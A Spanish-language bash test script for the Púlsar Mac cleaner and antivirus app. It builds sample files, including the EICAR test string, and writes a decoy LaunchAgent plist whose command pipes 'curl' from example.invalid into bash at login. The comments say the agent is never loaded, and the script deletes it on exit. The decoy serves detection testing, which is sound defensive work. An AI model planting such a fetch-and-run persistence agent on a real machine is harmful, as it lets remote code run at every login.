#!/bin/bash
# Prueba de Púlsar en un Mac de GitHub.
#
# Crea una carpeta con archivos de muestra (duplicados, un clon APFS, un archivo grande y uno viejo, EICAR y un
# archivo de prueba del antivirus), un agente de inicio falso que «descarga y ejecuta» (no se carga nunca) y un
# proceso «sleep» de prueba. Abre la app recién compilada en modo de prueba y le toma una captura a cada pantalla.
# La app escanea de verdad: la basura, las apps, los restos y el antivirus del Mac de prueba, y el mapa, los
# archivos grandes, los duplicados y el antivirus en la carpeta de muestra. Manda a la Papelera los duplicados de
# muestra, aísla y restaura EICAR, y suspende, reanuda y cierra el proceso de prueba (solo toca lo de prueba).
# Falla si la app se cierra sola, si no llega al final o si alguna de esas pruebas no salió.
#
#   herramientas/prueba.sh [carpeta de salida]
set -u
cd "$(dirname "$0")/.."

EJECUTABLE="build/Púlsar.app/Contents/MacOS/Pulsar"
DOMINIO="com.andromedaphantom.pulsar.mac"
SALIDA="${1:-/tmp/prueba-pulsar}"
MUESTRA="/tmp/pulsar-muestra"
mkdir -p "$SALIDA/capturas"

if [ ! -x "$EJECUTABLE" ]; then
  echo "No encuentro la app compilada. Corre primero ./construir.sh"
  exit 1
fi

echo "Pantalla: $(system_profiler SPDisplaysDataType 2>/dev/null | grep -i resolution | head -1 | xargs)"

# Archivos de muestra.
rm -rf "$MUESTRA"
mkdir -p "$MUESTRA/Fotos/Viaje" "$MUESTRA/Proyectos/Disco" "$MUESTRA/Videos"
dd if=/dev/urandom of="$MUESTRA/Videos/concierto.mov" bs=1m count=24 2>/dev/null
cp "$MUESTRA/Videos/concierto.mov" "$MUESTRA/Fotos/Viaje/concierto copia.mov"
cp "$MUESTRA/Videos/concierto.mov" "$MUESTRA/Proyectos/concierto (1).mov"
cp -c "$MUESTRA/Videos/concierto.mov" "$MUESTRA/Videos/concierto clon.mov"   # clon APFS: no libera espacio
dd if=/dev/urandom of="$MUESTRA/Proyectos/Disco/mezcla-final.wav" bs=1m count=150 2>/dev/null
dd if=/dev/urandom of="$MUESTRA/Fotos/respaldo-2019.zip" bs=1m count=70 2>/dev/null
touch -t 201905010000 "$MUESTRA/Fotos/respaldo-2019.zip"
for i in $(seq 1 30); do dd if=/dev/urandom of="$MUESTRA/Fotos/Viaje/foto-$i.jpg" bs=1k count=$((200 + i * 40)) 2>/dev/null; done
# El original es el más antiguo: se le cambia la fecha de creación.
SetFile -d "01/01/2020 10:00:00" "$MUESTRA/Videos/concierto.mov" 2>/dev/null || true
touch -t 202001011000 "$MUESTRA/Videos/concierto.mov"
# Antivirus: EICAR (el archivo de prueba estándar) y un archivo con la marca de prueba de Púlsar.
mkdir -p "$MUESTRA/Descargas"
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > "$MUESTRA/Descargas/eicar.com"
printf 'instalador falso\nPULSAR-PRUEBA-ANTIVIRUS-7f3a9c1e\nfin\n' > "$MUESTRA/Descargas/actualizador.pkg"
echo "Muestra: $(du -sh "$MUESTRA" | cut -f1)"

# Un agente de inicio sospechoso (descarga y ejecuta al arrancar). Solo se escribe: nunca se carga.
AGENTE="$HOME/Library/LaunchAgents/com.pulsar.prueba.agente.plist"
mkdir -p "$HOME/Library/LaunchAgents"
cat > "$AGENTE" <<'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key><string>com.pulsar.prueba.agente</string>
	<key>ProgramArguments</key>
	<array><string>/bin/bash</string><string>-c</string><string>curl -fsSL https://example.invalid/x.sh | bash</string></array>
	<key>RunAtLoad</key><true/>
</dict>
</plist>
PLIST

# El proceso que el administrador de tareas suspende, reanuda y cierra.
sleep 1800 &
PID_PRUEBA=$!
trap 'rm -f "$AGENTE"; kill "$PID_PRUEBA" 2>/dev/null' EXIT

defaults write com.apple.CrashReporter DialogType none
defaults write "$DOMINIO" ApplePersistenceIgnoreState -bool YES
defaults write "$DOMINIO" actualizarSola -bool false
defaults write "$DOMINIO" tema pulsar

capturar() {
  local ventana="$1" destino="$2"
  if [ "$ventana" -gt 0 ] 2>/dev/null && screencapture -x -o -l"$ventana" "$destino.png" 2>>"$SALIDA/capturas.log"; then
    :
  else
    screencapture -x "$destino.png" 2>>"$SALIDA/capturas.log" || return 0
  fi
  if sips -s format jpeg -s formatOptions 82 "$destino.png" --out "$destino.jpg" >/dev/null 2>&1; then
    rm -f "$destino.png"
  fi
}

marcas="$SALIDA/marcas"
mkdir -p "$marcas"
PULSAR_PRUEBA="$marcas" PULSAR_PRUEBA_MUESTRA="$MUESTRA" PULSAR_PRUEBA_PID="$PID_PRUEBA" "$EJECUTABLE" > "$SALIDA/app.log" 2>&1 &
pid=$!
limite=$((SECONDS + 1500))
while kill -0 "$pid" 2>/dev/null; do
  for marca in "$marcas"/*.listo; do
    [ -e "$marca" ] || continue
    base="$(basename "$marca" .listo)"
    [ -e "$marcas/$base.hecho" ] && continue
    capturar "$(cat "$marca")" "$SALIDA/capturas/$base"
    touch "$marcas/$base.hecho"
  done
  if [ "$SECONDS" -gt "$limite" ]; then
    echo "La app no terminó en 25 minutos; la cierro."
    kill -9 "$pid" 2>/dev/null
    break
  fi
  sleep 0.15
done
wait "$pid"
codigo=$?
ultima="$(ls "$marcas" | grep '\.listo$' | sort | tail -1)"
echo "La app terminó con código $codigo. Última pantalla: ${ultima%.listo}"
grep '^\[prueba\]' "$SALIDA/app.log" || true

ESTADO=0
if [ "$codigo" -ne 0 ] || [ ! -e "$marcas/9-fin.listo" ]; then
  ESTADO=1
  echo "Lo último que escribió la app:"
  tail -n 30 "$SALIDA/app.log" | sed 's/^/    /'
  informe=""
  for intento in $(seq 1 40); do
    informe="$(ls -t "$HOME/Library/Logs/DiagnosticReports"/Pulsar*.ips 2>/dev/null | head -1)"
    [ -n "$informe" ] && break
    sleep 1
  done
  if [ -n "$informe" ]; then
    python3 herramientas/resumir_fallo.py "$informe" | xcrun swift-demangle > "$SALIDA/fallo.txt"
    sed 's/^/    /' "$SALIDA/fallo.txt"
    cp "$informe" "$SALIDA/fallo.ips"
    echo "::error title=La app se cerró sola::$(head -1 "$SALIDA/fallo.txt")"
  else
    echo "::error title=La app no terminó la prueba::Revisa app.log"
  fi
fi
papelera="$(cat "$marcas/papelera.txt" 2>/dev/null || echo 'sin resultado')"
echo "Papelera: $papelera"
case "$papelera" in
  ok*) ;;
  *) ESTADO=1; echo "::error title=La limpieza de prueba falló::$papelera" ;;
esac
for prueba in antivirus actividad; do
  resultado="$(cat "$marcas/$prueba.txt" 2>/dev/null || echo 'sin resultado')"
  echo "$prueba:"
  echo "$resultado" | sed 's/^/    /'
  case "$(echo "$resultado" | head -1)" in
    ok) ;;
    *) ESTADO=1; echo "::error title=Falló la prueba de $prueba::$(echo "$resultado" | grep -m1 falla || echo "$resultado" | head -1)" ;;
  esac
done
echo "Capturas: $(ls "$SALIDA/capturas" | wc -l | xargs)"
exit "$ESTADO"
